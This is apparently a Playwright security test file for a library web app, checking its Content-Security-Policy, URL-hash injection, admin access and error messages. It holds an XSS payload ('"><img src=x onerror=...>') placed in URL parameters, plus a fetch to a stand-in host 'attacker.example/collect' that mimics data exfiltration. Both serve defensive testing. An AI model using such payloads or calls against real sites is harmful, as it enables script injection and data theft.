import { API, expect, test } from "../support/fixtures.mjs";

test.describe("Content-Security-Policy", () => {
  test.use({ allowedProblems: ["Content Security Policy", "Content-Security-Policy", "missing-on-purpose", "404 (Not Found)", "attacker.example"] });

  test("blocks injected scripts, eval, outside requests, frames and styles", async ({ page }) => {
    // Answer the outside host locally so that only the CSP can block it.
    await page.route("https://attacker.example/**", (route) =>
      route.fulfill({ contentType: "text/javascript", headers: { "Access-Control-Allow-Origin": "*" }, body: "window.externalRan = true;" }),
    );
    await page.goto("/");
    await expect(page.locator(".item-card").first()).toBeVisible();

    const result = await page.evaluate(async () => {
      const blocked = new Set();
      document.addEventListener("securitypolicyviolation", (event) => blocked.add(event.effectiveDirective));

      const inline = document.createElement("script");
      inline.textContent = "window.inlineRan = true;";
      document.body.append(inline);

      const holder = document.createElement("div");
      holder.innerHTML = '<img src="/missing-on-purpose" onerror="window.handlerRan = true">';
      const failed = new Promise((resolve) => holder.firstChild.addEventListener("error", resolve));
      document.body.append(holder);
      await failed;

      const external = document.createElement("script");
      external.src = "https://attacker.example/x.js";
      const settled = new Promise((resolve) => {
        external.onload = resolve;
        external.onerror = resolve;
      });
      document.body.append(external);
      await settled;

      const style = document.createElement("style");
      style.textContent = "body { outline: 7px solid red; }";
      document.head.append(style);
      const frame = document.createElement("iframe");
      frame.src = "https://attacker.example/frame";
      document.body.append(frame);

      const leaked = await fetch("https://attacker.example/collect").then(() => true, () => false);
      let evaluated = true;
      try {
        window.eval("1"); // eslint-disable-line no-eval -- must be blocked
      } catch {
        evaluated = false;
      }
      await new Promise((resolve) => setTimeout(resolve, 200)); // violation events are asynchronous
      return {
        evaluated,
        inline: Boolean(window.inlineRan),
        handler: Boolean(window.handlerRan),
        external: Boolean(window.externalRan),
        styled: getComputedStyle(document.body).outlineWidth === "7px",
        framed: !blocked.has("frame-src"),
        leaked,
      };
    });

    expect(result).toEqual({ evaluated: false, inline: false, handler: false, external: false, styled: false, framed: false, leaked: false });
  });
});

test.describe("unknown address", () => {
  test.use({ allowedProblems: ["/no-such-page", "404 (Not Found)"] });

  test("answers 404 and still shows the library", async ({ page }) => {
    const response = await page.goto("/no-such-page");
    expect(response.status()).toBe(404);
    await expect(page.locator(".item-card").first()).toBeVisible();
  });
});

test("the address cannot inject markup", async ({ page }) => {
  const payload = encodeURIComponent('"><img src=x onerror=window.injected=1>');
  for (const hash of [`#/?q=${payload}`, `#/?item=${payload}`, `#/?category=${payload}&panel=${payload}`, `#/${payload}`]) {
    await page.goto(`/${hash}`);
    await expect(page.locator(".site-main")).not.toBeEmpty();
    expect(await page.locator('img[src="x"]').count(), hash).toBe(0);
    expect(await page.evaluate(() => window.injected), hash).toBeUndefined();
  }
});

test("a visitor gets no admin interface, even when asking for it", async ({ page }) => {
  const adminRequests = [];
  page.on("request", (request) => request.url().includes("/api/admin/") && adminRequests.push(request.url()));
  await page.goto("/#/?panel=new");
  await expect(page.locator(".item-card").first()).toBeVisible();
  await expect(page.getByRole("dialog")).toHaveCount(0);
  await expect(page.getByRole("button", { name: "Edit mode" })).toHaveCount(0);
  expect(adminRequests).toEqual([]);
});

test.describe("API unavailable", () => {
  test.use({ allowedProblems: ["/api/library", "500 (Internal Server Error)"] });

  test("shows a plain message without technical details", async ({ page }) => {
    await page.route(`${API}/api/library`, (route) => route.fulfill({ status: 500, headers: { "Access-Control-Allow-Origin": "*" }, body: "internal detail" }));
    await page.goto("/");
    const main = page.locator(".site-main");
    await expect(main).toContainText(/can.t be reached/i);
    await expect(main).not.toContainText(/http|500|internal detail/i);
  });
});
